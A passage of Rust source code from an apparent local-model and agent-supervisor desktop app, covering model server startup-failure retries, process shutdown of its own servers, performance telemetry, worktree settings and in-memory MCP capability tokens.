    vision_enabled: bool,
}

impl Running {
    fn no_vision_reason(&self) -> Option<String> {
        if self.vision_enabled {
            return None;
        }
        match &self.server {
            ModelServer::Mlx(_) => Some(format!(
                "{} is running on text-only mlx-lm, which does not support image attachments yet. Remove the image or switch to a GGUF, Splash, or MoEShift model with a vision projector (mmproj).",
                self.model.name
            )),
            ModelServer::Llama(_) | ModelServer::Splash(_) | ModelServer::Moeshift(_) => Some(format!(
                "{} is loaded without a vision projector (mmproj). Open Settings → Models → On this Mac → Add-ons to download its vision projector, then reload the model.",
                self.model.name
            )),
            ModelServer::Basalt(_) => Some(format!(
                "{} does not bundle a vision projector in its .basalt pack. Remove the image or switch to a multimodal model.",
                self.model.name
            )),
        }
    }
}

/// Persisted per-model performance telemetry remembered across restarts for the model picker:
/// observed decode speed (tok/s) and average tokens consumed per completed task/turn.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
pub struct ModelPerfStats {
    /// Number of completed chat tasks/turns recorded for this model.
    #[serde(default)]
    pub tasks: u64,
    /// Total tokens (prompt + completion) across completed tasks.
    #[serde(default)]
    pub total_tokens: u64,
    /// Total generated completion tokens across completed tasks.
    #[serde(default)]
    pub completion_tokens: u64,
    /// Running average decode speed in tokens/sec.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub avg_decode_tps: Option<f64>,
    /// Most recently observed decode speed in tokens/sec.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub last_decode_tps: Option<f64>,
    /// Count of valid decode-speed samples accumulated in `tps_sum`.
    #[serde(default)]
    pub tps_samples: u64,
    /// Sum of valid decode-speed samples.
    #[serde(default)]
    pub tps_sum: f64,
    /// Unix timestamp (seconds) when stats were last updated.
    #[serde(default)]
    pub last_used_unix: u64,
}

impl ModelPerfStats {
    /// Observed decode speed in tokens/sec (running average, falling back to last sample).
    pub fn decode_tps(&self) -> Option<f64> {
        self.avg_decode_tps
            .or(self.last_decode_tps)
            .filter(|t| t.is_finite() && *t > 0.0)
    }

    /// Average total tokens per completed task/turn.
    pub fn avg_tokens_per_task(&self) -> Option<u64> {
        (self.tasks > 0 && self.total_tokens > 0).then(|| self.total_tokens / self.tasks)
    }

    /// Records a decode speed sample (tok/s), updating both `last_decode_tps` and `avg_decode_tps`.
    pub fn record_decode_tps(&mut self, tps: f64, now_unix: u64) {
        if !tps.is_finite() || tps <= 0.0 || tps > 100_000.0 {
            return;
        }
        self.last_decode_tps = Some(tps);
        self.tps_samples = self.tps_samples.saturating_add(1);
        self.tps_sum += tps;
        self.avg_decode_tps = Some(self.tps_sum / self.tps_samples as f64);
        self.last_used_unix = now_unix;
    }

    /// Records a completed task's token usage and optional decode speed.
    pub fn record_task(
        &mut self,
        decode_tps: Option<f64>,
        total_tokens: u64,
        completion_tokens: u64,
        now_unix: u64,
    ) {
        if total_tokens > 0 || completion_tokens > 0 {
            self.tasks = self.tasks.saturating_add(1);
            self.total_tokens = self.total_tokens.saturating_add(total_tokens);
            self.completion_tokens = self.completion_tokens.saturating_add(completion_tokens);
            self.last_used_unix = now_unix;
        }
        if let Some(tps) = decode_tps {
            self.record_decode_tps(tps, now_unix);
        }
    }

    /// Formats a compact summary for model picker subtitles (e.g. `"112 tok/s · 14k tok/task"`).
    pub fn compact_picker_summary(&self) -> Option<String> {
        let mut parts: Vec<String> = Vec::new();
        if let Some(tps) = self.decode_tps() {
            let formatted = if tps >= 10.0 {
                format!("{:.0} tok/s", tps)
            } else {
                format!("{:.1} tok/s", tps)
            };
            parts.push(formatted);
        }
        if let Some(avg_tok) = self.avg_tokens_per_task() {
            parts.push(format!("{} tok/task", format_compact_tokens(avg_tok)));
        }
        (!parts.is_empty()).then(|| parts.join(" · "))
    }
}

fn format_compact_tokens(tokens: u64) -> String {
    if tokens >= 1_000_000 {
        format!("{:.1}M", tokens as f64 / 1_000_000.0)
    } else if tokens >= 10_000 {
        format!("{}k", (tokens + 500) / 1_000)
    } else if tokens >= 1_000 {
        format!("{:.1}k", tokens as f64 / 1_000.0)
    } else {
        format!("{tokens}")
    }
}

/// Optional companion add-ons available in a GGUF model's Hugging Face repository.
#[derive(Debug, Clone, Default)]
pub struct CompanionAddons {
    pub mmprojs: Vec<hub::RemoteFile>,
    pub engrams: Vec<hub::RemoteFile>,
}

/// Companion add-ons currently present on disk for an installed model.
#[derive(Debug, Clone, Default)]
pub struct InstalledCompanions {
    pub mmproj: Option<std::path::PathBuf>,
    pub engram: Option<runtime::CompanionEngram>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CompanionKind {
    Mmproj,
    Engram,
    Other,
}

fn companion_kind_for_path(path: &str) -> CompanionKind {
    let lower = path.replace('\\', "/").to_ascii_lowercase();
    let file = lower.rsplit('/').next().unwrap_or(&lower);
    if file.starts_with("mmproj") {
        CompanionKind::Mmproj
    } else if lower.split('/').any(|seg| seg == "engram")
        || lower.contains("-engram-")
        || lower.contains("_engram_")
        || file.starts_with("engram")
        || lower.contains("engram")
    {
        CompanionKind::Engram
    } else {
        CompanionKind::Other
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum GgufStartupHint {
    Parallel,
    KvCache,
    OutOfMemory,
    Mmproj,
    Ple,
    LazyEngram,
    Speculative,
    Unknown,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum GgufRetryAction {
    SingleSlot,
    KvF16,
    OffloadKvToRam,
    DropMmproj,
    DropPle,
    DowngradeLazyEngram,
    DowngradeSpeculative,
    GiveUp,
}

fn classify_gguf_startup_failure(log: &str) -> GgufStartupHint {
    let lower = log.to_ascii_lowercase();
    let has_parallel_error_line = lower.lines().any(|line| {
        let is_err = line.contains("error")
            || line.contains("fail")
            || line.contains("unsupported")
            || line.contains("invalid")
            || line.contains("unknown")
            || line.contains("unrecognized");
        (line.contains("kv-unified") || line.contains("kv_unified")) && is_err
    });
    if has_parallel_error_line {
        return GgufStartupHint::Parallel;
    }
    // Match KV-cache / flash-attention errors line-by-line so benign startup metadata lines
    // (such as `type q8_0: 120 tensors` and `llama_kv_cache: ...`) never combine across lines to
    // mask an actual mmproj, --ple, --lazy-mode, or speculative-decoding failure.
    let has_kv_error_line = lower.lines().any(|line| {
        let is_err = line.contains("error")
            || line.contains("fail")
            || line.contains("unsupported")
            || line.contains("invalid")
            || line.contains("unknown")
            || line.contains("assert");
        line.contains("cache-type")
            || (line.contains("ggml_flash_attn") && is_err)
            || ((line.contains("flash_attn") || line.contains("flash attention")) && is_err)
            || (line.contains("kv cache")
                && (is_err || line.contains("q8_0") || line.contains("q4_0")))
            || ((line.contains("q8_0") || line.contains("q4_0"))
                && is_err
                && (line.contains("cache") || line.contains("attn") || line.contains("kv")))
    });
    if has_kv_error_line {
        return GgufStartupHint::KvCache;
    }
    if lower.contains("mmproj")
        || lower.contains("mtmd")
        || lower.contains("clip_model_load")
        || lower.contains("projector")
    {
        return GgufStartupHint::Mmproj;
    }
    if lower.contains("--ple")
        || lower.contains("ple_path")
        || lower.contains("ple file")
        || lower.contains("per-layer-embedding")
        || lower.contains("per_layer_embedding")
    {
        return GgufStartupHint::Ple;
    }
    if lower.contains("lazy-mode")
        || lower.contains("load-mode")
        || lower.contains("per_layer_token_embd")
        || (lower.contains("engram")
            && (lower.contains("oom")
                || lower.contains("out of memory")
                || lower.contains("failed to alloc")
                || lower.contains("mmap")
                || lower.contains("lazy")))
    {
        return GgufStartupHint::LazyEngram;
    }
    if lower.contains("speculative")
        || lower.contains("spec-type")
        || lower.contains("spec-draft")
        || lower.contains("draft model")
        || lower.contains("model-draft")
        || lower.contains("--draft")
        || lower.contains("ngram")
        || (lower.contains("draft")
            && (lower.contains("vocab")
                || lower.contains("mismatch")
                || lower.contains("incompatible")
                || lower.contains("failed")
                || lower.contains("error")))
    {
        return GgufStartupHint::Speculative;
    }
    if lower.contains("out of memory")
        || lower.contains("cuda_error_out_of_memory")
        || lower.contains("cudamalloc failed")
        || lower.contains("vk_error_out_of_device_memory")
        || lower.contains("failed to allocate")
        || lower.contains("insufficient memory")
    {
        return GgufStartupHint::OutOfMemory;
    }
    GgufStartupHint::Unknown
}

#[derive(Debug, Clone, Copy)]
struct GgufRetryCaps {
    can_reduce_parallel: bool,
    can_kv_f16: bool,
    can_offload_kv_to_ram: bool,
    has_mmproj: bool,
    has_ple: bool,
    can_downgrade_engram: bool,
    can_downgrade_spec: bool,
}

fn choose_gguf_retry_action(hint: GgufStartupHint, caps: GgufRetryCaps) -> GgufRetryAction {
    // 1. Honor the specific failure diagnostic first without stripping unrelated capabilities.
    match hint {
        GgufStartupHint::Parallel if caps.can_reduce_parallel => return GgufRetryAction::SingleSlot,
        GgufStartupHint::KvCache if caps.can_kv_f16 => return GgufRetryAction::KvF16,
        GgufStartupHint::OutOfMemory if caps.can_reduce_parallel => {
            return GgufRetryAction::SingleSlot;
        }
        GgufStartupHint::OutOfMemory if caps.can_offload_kv_to_ram => {
            return GgufRetryAction::OffloadKvToRam;
        }
        GgufStartupHint::Mmproj if caps.has_mmproj => return GgufRetryAction::DropMmproj,
        GgufStartupHint::Ple if caps.has_ple => return GgufRetryAction::DropPle,
        GgufStartupHint::LazyEngram if caps.can_downgrade_engram => {
            return GgufRetryAction::DowngradeLazyEngram;
        }
        GgufStartupHint::Speculative if caps.can_downgrade_spec => {
            return GgufRetryAction::DowngradeSpeculative;
        }
        _ => {}
    }
    // 2. Fallback order when logs don't pinpoint a cause: try 16-bit KV cache, then drop extra
    //    parallel slots before stripping speculative decoding, Engram placement, `--ple`,
    //    `--mmproj`, or spilling KV to host RAM.
    if caps.can_kv_f16 {
        GgufRetryAction::KvF16
    } else if caps.can_reduce_parallel {
        GgufRetryAction::SingleSlot
    } else if caps.can_downgrade_spec {
        GgufRetryAction::DowngradeSpeculative
    } else if caps.can_downgrade_engram {
        GgufRetryAction::DowngradeLazyEngram
    } else if caps.has_ple {
        GgufRetryAction::DropPle
    } else if caps.has_mmproj {
        GgufRetryAction::DropMmproj
    } else if caps.can_offload_kv_to_ram {
        GgufRetryAction::OffloadKvToRam
    } else {
        GgufRetryAction::GiveUp
    }
}

fn is_qwen4_model(model: &CatalogModel) -> bool {
    model.arch.to_ascii_lowercase().starts_with("qwen4")
        || model.repo.to_ascii_lowercase().contains("qwen4")
        || model.name.to_ascii_lowercase().contains("qwen4")
}

/// Returns the command line of a live (non-zombie) Unix process `pid`, or `None` once exited.
#[cfg(unix)]
fn parse_live_ps_output(stdout: &[u8]) -> Option<String> {
    let text = String::from_utf8_lossy(stdout);
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return None;
    }
    let mut parts = trimmed.splitn(2, char::is_whitespace);
    let stat = parts.next().unwrap_or("");
    if stat.starts_with('Z') {
        return None;
    }
    let cmd = parts.next().unwrap_or("").trim();
    (!cmd.is_empty()).then(|| cmd.to_string())
}

fn read_live_pid_command_sync(pid: u32) -> Option<String> {
    #[cfg(unix)]
    {
        let out = std::process::Command::new("/bin/ps")
            .args(["-ww", "-o", "stat=,command=", "-p", &pid.to_string()])
            .output()
            .ok()?;
        if !out.status.success() {
            return None;
        }
        parse_live_ps_output(&out.stdout)
    }
    #[cfg(not(unix))]
    {
        let _ = pid;
        None
    }
}

#[cfg(unix)]
async fn read_live_pid_command(pid: u32) -> Option<String> {
    let out = tokio::process::Command::new("/bin/ps")
        .args(["-ww", "-o", "stat=,command=", "-p", &pid.to_string()])
        .output()
        .await
        .ok()?;
    if !out.status.success() {
        return None;
    }
    parse_live_ps_output(&out.stdout)
}

/// Gracefully terminates a loading model server process group (`SIGTERM` → wait up to 2s →
/// `SIGKILL` escalation if still alive with the same command line so PID reuse is never harmed).
async fn terminate_loading_pid(pid: u32, known_cmd: Option<String>) {
    #[cfg(unix)]
    {
        let initial_cmd = match known_cmd {
            Some(cmd) => Some(cmd),
            None => read_live_pid_command(pid).await,
        };
        let Some(expected_cmd) = initial_cmd else {
            return;
        };
        let pg = format!("-{pid}");
        let pid_str = pid.to_string();
        let _ = tokio::process::Command::new("/bin/kill")
            .args(["-TERM", &pg])
            .status()
            .await;
        let _ = tokio::process::Command::new("/bin/kill")
            .arg(&pid_str)
            .status()
            .await;
        let deadline = Instant::now() + Duration::from_secs(2);
        while Instant::now() < deadline {
            if read_live_pid_command(pid).await.as_deref() != Some(expected_cmd.as_str()) {
                return;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        if read_live_pid_command(pid).await.as_deref() == Some(expected_cmd.as_str()) {
            tracing::warn!("force-killing unresponsive loading model server (pid {pid})");
            let _ = tokio::process::Command::new("/bin/kill")
                .args(["-KILL", &pg])
                .status()
                .await;
            let _ = tokio::process::Command::new("/bin/kill")
                .args(["-KILL", &pid_str])
                .status()
                .await;
            let kill_deadline = Instant::now() + Duration::from_millis(500);
            while Instant::now() < kill_deadline {
                if read_live_pid_command(pid).await.as_deref() != Some(expected_cmd.as_str()) {
                    return;
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
        }
    }
    #[cfg(not(unix))]
    let _ = (pid, known_cmd);
}

/// Where the judge stands, for Settings.
#[derive(Debug, Clone, Default, Serialize)]
#[serde(tag = "state", rename_all = "lowercase")]
pub enum JudgeStatus {
    /// Off, or on with no model running.
    #[default]
    Idle,
    Loading,
    Running,
    Failed { error: String },
}

/// Cumulative tool-call verdict totals seen by the guard during this session.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize)]
pub struct GuardTotals {
    pub total: u64,
    pub passed: u64,
    pub suspicious: u64,
    pub flagged: u64,
    pub blocked: u64,
}

/// Result of an authenticated live health probe against the local guard `/v1/models` endpoint.
#[derive(Debug, Clone, Serialize)]
pub struct GuardProbeResult {
    pub status: u16,
    pub latency_ms: u64,
    pub model_count: usize,
    pub models: Vec<String>,
    pub url: String,
}

type OnDemandLoadSender = tokio::sync::watch::Sender<Option<Result<(), String>>>;

type UnloadingReservation = (u64, u64, tokio::sync::watch::Receiver<bool>);

/// Live progress state for 1-click in-app Apple `container` (Linux VM) installation.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub enum ContainerInstallStatus {
    #[default]
    Idle,
    Downloading {
        downloaded: u64,
        total: Option<u64>,
    },
    Verifying,
    WaitingForInstaller {
        version: String,
    },
    Initializing,
    Ready,
    Failed {
        error: String,
    },
}

impl ContainerInstallStatus {
    pub fn is_active(&self) -> bool {
        matches!(
            self,
            Self::Downloading { .. }
                | Self::Verifying
                | Self::WaitingForInstaller { .. }
                | Self::Initializing
        )
    }

    pub fn label(&self) -> String {
        match self {
            Self::Idle => "Install Linux VM…".into(),
            Self::Downloading { downloaded, total } => match total {
                Some(t) if *t > 0 => {
                    let pct = ((*downloaded as f64 / *t as f64) * 100.0).clamp(0.0, 100.0) as u32;
                    format!("Downloading ({pct}%)…")
                }
                _ => {
                    let mb = *downloaded as f64 / (1024.0 * 1024.0);
                    format!("Downloading ({mb:.1} MB)…")
                }
            },
            Self::Verifying => "Verifying Apple signature…".into(),
            Self::WaitingForInstaller { version } => {
                format!("Complete Installer ({version})…")
            }
            Self::Initializing => "Starting Linux VM runtime…".into(),
            Self::Ready => "Linux VM ready".into(),
            Self::Failed { .. } => "Retry install…".into(),
        }
    }
}

pub struct App {
    pub paths: Paths,
    pub hardware: Hardware,
    pub catalog: Catalog,
    pub settings: Mutex<Settings>,
    pub guard: Mutex<Option<GuardServer>>,
    /// Zero-MITM HTTP CONNECT egress proxy (loopback TCP + private Unix socket for Linux VMs).
    pub egress: Mutex<Option<EgressServer>>,
    /// Live state of in-app Apple `container` `.pkg` download, verification, and bootstrap.
    pub container_install_status: Mutex<ContainerInstallStatus>,
    /// UI-agnostic event bus for Tauri and GPUI windows + tray controllers.
    pub bus: EventBus,
    /// The model servers, by installed model id.
    running: tokio::sync::Mutex<HashMap<String, Running>>,
    /// Loaded, loading and failed models, most recently used first.
    models: Mutex<Vec<LoadedModel>>,
    /// Last activity timestamp per running model id (for idle auto-unload).
    last_activity: Mutex<HashMap<String, Instant>>,
    /// Active in-flight guard requests per running model id.
    active_calls: Mutex<HashMap<String, usize>>,
    /// Serializes on-demand model loads triggered by incoming external harness requests.
    on_demand_load_lock: tokio::sync::Mutex<()>,
    /// In-flight on-demand background loads keyed by model id so concurrent callers coalesce
    /// without holding `on_demand_load_lock` or letting client disconnects kill `load_model`.
    on_demand_loads: Mutex<HashMap<String, OnDemandLoadSender>>,
    next_load_id: AtomicU64,
    /// PIDs of model servers currently starting (`wait_ready`), so quit can stop them too.
    loading_pids: Mutex<HashMap<u64, u32>>,
    /// Models currently draining (`save_conversation` + `server.stop()`, or cancelling a `Loading`
    /// server), holding their GPU/RAM reservation and a completion watch channel so reloads wait
    /// until the process exits.
    unloading_models: Arc<Mutex<HashMap<String, UnloadingReservation>>>,
    /// Serializes `start_server` / `stop_server` transitions so concurrent callers never double-bind
    /// the guard port or race stop against Chat Mode auto-start.
    server_lifecycle: tokio::sync::Mutex<()>,
    /// Serializes `update_judge` / `set_judge` mutations so rapid toggles never drop updates.
    judge_lock: tokio::sync::Mutex<()>,
    judge_server: tokio::sync::Mutex<Option<LlamaServer>>,
    /// Single-flight guard preventing concurrent `sync_judge` calls from double-spawning `llama-server`.
    judge_starting: AtomicBool,
    /// Set when a concurrent `sync_judge` coalesced onto an in-flight start and wants a re-check.
    judge_resync_needed: AtomicBool,
    /// Active judge client (shared between the HTTP guard proxy and protocol-level ACP supervision).
    active_judge: Mutex<Option<Judge>>,
    pub judge_status: Mutex<JudgeStatus>,
    /// Active download cancellation flags, by download id.
    pub downloads: Mutex<HashMap<String, Arc<AtomicBool>>>,
    /// Latest progress snapshot of every in-flight download, for newly opened windows.
    active_downloads: Mutex<HashMap<String, DownloadEvent>>,
    /// How to start each pausable in-flight download again, by download id.
    resumable_downloads: Mutex<HashMap<String, crate::paused_downloads::ResumeKind>>,
    /// Downloads the user asked to pause whose tasks haven't stopped yet.
    pausing_downloads: Mutex<HashSet<String>>,
    /// Paused downloads (saved, so Resume works after a restart).
    pub paused_downloads: crate::paused_downloads::PausedDownloads,
    pub events: Mutex<VecDeque<CallEvent>>,
    guard_totals: Mutex<GuardTotals>,
    /// Persistent daily local usage history (tokens, requests, per-model totals, guard counts).
    pub usage_history: Arc<crate::usage_history::UsageHistoryStore>,
    /// Models other apps downloaded, from the last scan.
    pub discovery: Mutex<Discovery>,
    /// Other Agent Superviser machines: discovery, pairing, peer API and their models.
    pub peers: Arc<crate::peers::Peers>,
    /// Tasks sent to and from paired machines.
    pub peer_tasks: Arc<crate::peer_tasks::PeerTasks>,
    /// Cached result of [`App::installed`] so UI `render()` calls never walk `paths.models()` per frame.
    installed_cache: Mutex<Option<Vec<InstalledModel>>>,
    /// Cached result of [`App::judge_installed`] so UI `render()` calls never read the judge manifest per frame.
    judge_installed_cache: Mutex<Option<Option<InstalledModel>>>,
    /// Generation counter incremented on every invalidation so a concurrent stale scan cannot
    /// overwrite a newer invalidation.
    installed_cache_gen: AtomicU64,
    /// Serializes project mutations so concurrent UI updates cannot clobber each other.
    project_update_lock: Mutex<()>,
    /// The built-in agent's turns in progress.
    pub chats: crate::agent::Chats,
    /// OpenCode, run headless for the chat window, by project.
    pub engines: crate::acp::Engines,
    /// First-class sub-agents triggered in OpenCode ACP or the built-in agent (persisted per session).
    pub subagents: Arc<crate::subagents::SubagentTracker>,
    /// Turn-level Git workspace checkpoints for `/rewind` and "This Chat" diff view.
    pub checkpoints: Arc<crate::checkpoints::CheckpointStore>,
    /// Per-turn token stats of built-in harness chats, keyed by message index.
    pub turn_stats: Arc<crate::turn_stats::TurnStatsStore>,
    /// Offline Kiwix ZIM knowledge libraries, lazy `kiwix-serve` lifecycle, and per-chat citations.
    pub knowledge: Arc<crate::knowledge::KnowledgeManager>,
    /// Live RSS/Atom news feeds and Open-Meteo weather tools for internet-enabled projects.
    pub feeds: Arc<crate::feeds::FeedsManager>,
    /// Local speech-to-text models (Cohere Transcribe 2.0, Parakeet V3, Whisper, Miskal, Silero VAD), file transcription, and live meeting capture.
    pub speech: Arc<crate::speech::SpeechManager>,
    /// Native full-duplex Omni-modal engine (`MiniCPM-o 5.5` via `llama-omni-server`, TTS off).
    pub omni: Arc<crate::omni_duplex::OmniDuplexManager>,
    /// Background GitHub PR watcher, CI poller, and auto-fix / auto-merge coordinator.
    pub pr_watcher: Arc<crate::pr_watch::PrWatcher>,
    /// Scheduled automations store and background task scheduler.
    pub automations: Arc<crate::automations::AutomationManager>,
    /// Host-side inter-thread reference, read-grant, transcript mirror, and thread creation coordinator.
    pub threads: Arc<crate::threads::ThreadCoordinator>,
    /// In-memory host-only capability tokens and single-use mutation approval grants for
    /// `/projects/<id>/pr/mcp` and `/projects/<id>/threads/mcp` (never written to disk).
    pub mcp_caps: Arc<McpCapabilities>,
    /// The model each chat uses, by `project/chat`: switching a chat's model makes the next
    /// reply read the whole chat again, so each keeps its own.
    chat_models: Mutex<HashMap<String, String>>,
    /// Archived chats, as `project/chat -> archived_at_unix`: kept, but tucked into the
    /// collapsible Archived shelf. Timestamps drive optional automatic worktree cleanup.
    archived_chats: Mutex<BTreeMap<String, u64>>,
    snoozed_chats: Mutex<BTreeMap<String, u64>>,
    /// Subscription threads paused by a usage limit until it resets (see [`crate::usage_limit`]).
    pub limit_pauses: crate::usage_limit::LimitPauses,
    /// Pinned chats, as `project/chat`: kept at the top of the sidebar.
    pinned_chats: Mutex<BTreeSet<String>>,
    /// Per-chat linked Git worktree assignments, keyed by `project/chat`.
    chat_worktrees: Mutex<HashMap<String, ChatWorktree>>,
    /// Which thread started each agent-created thread, keyed by the child's `project/chat`.
    pub(crate) chat_parents: Mutex<HashMap<String, crate::thread_family::ChatParentLink>>,
    /// Custom user-assigned chat thread titles, keyed by `project/chat`.
    chat_titles: Mutex<Arc<HashMap<String, String>>>,
    /// Persisted per-model decode speed & tokens-per-task stats, keyed by model ID (or `sub:<provider>:<family>`).
    model_stats: Mutex<HashMap<String, ModelPerfStats>>,
    /// Shared thermal pacer throttling consecutive upstream inference calls in Auto / Quiet / Cool mode.
    thermal_pacer: Arc<ThermalPacer>,
    /// Each model's last conversation, on disk.
    pub conversations: Conversations,
    /// Shared localhost HTTP client (`no_proxy`, no redirects) for internal guard API calls.
    local_http: reqwest::Client,
    /// Persisted Agent Superviser app self-update check state (cached in memory for fast UI/tray reads).
    app_update_state: Mutex<AppUpdateState>,
    /// Live in-memory app update check/download/staging status.
    app_update_status: Mutex<AppUpdateStatus>,
    /// Cancellation flag for an active app update download.
    app_update_cancel: Arc<AtomicBool>,
    /// Serializes concurrent app update checks/downloads.
    app_update_lock: tokio::sync::Mutex<()>,
    /// Host memory pressure and what this app uses memory on, for the low-memory alert.
    pub memory_watch: crate::memory_watch::MemoryWatch,
}

fn default_worktree_auto_cleanup_days() -> Option<u32> {
    Some(7)
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct WorktreeStorageSummary {
    pub total_worktrees: usize,
    pub archived_worktrees: usize,
    pub eligible_for_cleanup: usize,
    pub orphaned_dirs: usize,
    pub total_bytes: u64,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct WorktreeCleanupReport {
    pub removed_worktrees: usize,
    pub removed_orphans: usize,
    pub skipped_dirty: usize,
    pub skipped_active: usize,
    pub reclaimed_bytes: u64,
    pub errors: Vec<String>,
}

/// Loads `archived-chats.json` (or legacy `settled-chats.json`), accepting both the new
/// `{ "project/chat": archived_at_unix }` map format and the legacy `["project/chat", ...]` array
/// format (stamping legacy entries with `now_unix` so they get a full retention grace period).
fn load_archived_chats_map(path: &Path, now_unix: u64) -> (BTreeMap<String, u64>, bool) {
    let raw = match std::fs::read_to_string(path) {
        Ok(s) => s,
        Err(_) => return (BTreeMap::new(), false),
    };
    if let Ok(map) = serde_json::from_str::<BTreeMap<String, u64>>(&raw) {
        return (map, false);
    }
    if let Ok(set) = serde_json::from_str::<BTreeSet<String>>(&raw) {
        let map = set.into_iter().map(|k| (k, now_unix)).collect();
        return (map, true);
    }
    tracing::warn!("failed parsing {}; starting fresh archived chats map", path.display());
    (BTreeMap::new(), false)
}

/// How a new chat thread chooses between the project's main checkout and a linked Git worktree.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WorktreeMode {
    /// Automatically create a linked worktree when the main checkout is occupied by another
    /// active thread (or has uncommitted changes), otherwise use the main checkout.
    #[default]
    Auto,
    /// Work directly in the project's main checkout on the current branch.
    Main,
    /// Always create a fresh linked Git worktree from the latest default branch.
    NewWorktree,
}

impl WorktreeMode {
    pub fn label(self) -> &'static str {
        match self {
            Self::Auto => "Auto worktree",
            Self::Main => "Main checkout",
            Self::NewWorktree => "New worktree",
        }
    }
}

/// Persisted linked Git worktree metadata attached to a single chat thread.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ChatWorktree {
    pub path: std::path::PathBuf,
    pub branch: String,
    pub base_branch: String,
}

/// Which host MCP endpoint a capability token authorizes.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum McpEndpointKind {
    Pr,
    Threads,
    Automations,
    HostBuild,
}

/// Verified metadata bound to one host-generated MCP capability token.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct McpCapability {
    pub endpoint: McpEndpointKind,
    pub project_id: String,
    pub backend: crate::acp::AcpBackend,
    pub engine_id: u64,
    pub session_id: Option<String>,
    /// `true` for trusted host subscription ACP harnesses (`Antigravity`, `Claude`, `Codex`,
    /// `OpenCodeGo`); `false` for sandboxed OpenCode ACP engines.
    pub trusted_host_client: bool,
}

#[derive(Debug, Clone)]
struct McpApprovalGrant {
    engine_id: Option<u64>,
    project_id: String,
    session_id: String,
    tool_name: String,
    target_project_id: Option<String>,
    explicit_user: bool,
    expires_at: Instant,
}

#[derive(Default)]
struct McpCapabilitiesState {
    tokens: HashMap<String, McpCapability>,
    approvals: Vec<McpApprovalGrant>,
}

const MCP_APPROVAL_TTL: Duration = Duration::from_secs(180);

/// Host-only in-memory registry of per-engine/per-project capability tokens and single-use
/// approval grants for `/projects/<id>/pr/mcp` and `/projects/<id>/threads/mcp`.
///
/// Tokens are generated with OS CSPRNG entropy, never persisted to disk, and never exposed to
/// sandbox-readable files or environment variables.
#[derive(Default)]
pub struct McpCapabilities {
    inner: Mutex<McpCapabilitiesState>,
}

impl McpCapabilities {
    pub fn new() -> Self {
        Self::default()
    }

    /// Issues (or reuses when `session_id` is already bound on the same engine + endpoint) a
    /// cryptographically random capability token scoped to `(endpoint, project_id, backend, engine_id)`.
    pub fn issue(
        &self,
        endpoint: McpEndpointKind,
        project_id: &str,
        backend: crate::acp::AcpBackend,
        engine_id: u64,
        session_id: Option<&str>,
        trusted_host_client: bool,
    ) -> String {
        self.issue_tracked(
            endpoint,
            project_id,
            backend,
            engine_id,
            session_id,
            trusted_host_client,
        )
        .0
    }

    /// Like [`Self::issue`], returning `(token, is_newly_issued)` so callers rolling back a failed
    /// `session/load` never revoke a reused capability token belonging to an already-open session.
    pub fn issue_tracked(
        &self,
        endpoint: McpEndpointKind,
        project_id: &str,
        backend: crate::acp::AcpBackend,
        engine_id: u64,
        session_id: Option<&str>,
        trusted_host_client: bool,
    ) -> (String, bool) {
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(sid) = session_id.filter(|s| !s.is_empty())
            && let Some((existing_tok, _)) = state.tokens.iter().find(|(_, cap)| {
                cap.endpoint == endpoint
                    && cap.engine_id == engine_id
                    && cap.project_id == project_id
                    && cap.backend == backend
                    && cap.session_id.as_deref() == Some(sid)
            })
        {
            return (existing_tok.clone(), false);
        }
        // 256-bit OS CSPRNG token (64 hex chars + prefix).
        let a = secrets::generate_key("as-cap-");
        let b = secrets::generate_key("");
        let token = format!("{a}{}", &b[..16]);
        state.tokens.insert(
            token.clone(),
            McpCapability {
                endpoint,
                project_id: project_id.to_string(),
                backend,
                engine_id,
                session_id: session_id.filter(|s| !s.is_empty()).map(str::to_string),
                trusted_host_client,
            },
        );
        (token, true)
    }

    /// Binds a newly created ACP `session_id` onto a capability token issued during `session/new`.
    pub fn bind_session(&self, token: &str, session_id: &str) {
        if token.is_empty() || session_id.is_empty() {
            return;
        }
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(cap) = state.tokens.get_mut(token)
            && cap.session_id.is_none()
        {
            cap.session_id = Some(session_id.to_string());
        }
    }

    /// Verifies that `token` is a valid, active capability for `(endpoint, project_id)`.
    pub fn verify(
        &self,
        token: &str,
        endpoint: McpEndpointKind,
        project_id: &str,
    ) -> Option<McpCapability> {
        if token.is_empty() || project_id.is_empty() {
            return None;
        }
        let state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        let cap = state.tokens.get(token)?;
        if cap.endpoint == endpoint && cap.project_id == project_id {
            Some(cap.clone())
        } else {
            None
        }
    }

    /// Revokes specific capability tokens (e.g. when `session/new` or `session/load` fails).
    pub fn revoke_tokens(&self, tokens: &[String]) {
        if tokens.is_empty() {
            return;
        }
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        for tok in tokens {
            state.tokens.remove(tok);
        }
    }

    /// Revokes all capability tokens and pending approval grants belonging to a stopped/restarted ACP engine.
    pub fn revoke_engine(&self, engine_id: u64) {
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state.tokens.retain(|_, cap| cap.engine_id != engine_id);
        state
            .approvals
            .retain(|g| g.engine_id != Some(engine_id));
    }

    /// Revokes capability tokens and pending approval grants bound to one deleted session.
    pub fn revoke_session(&self, engine_id: u64, session_id: &str) {
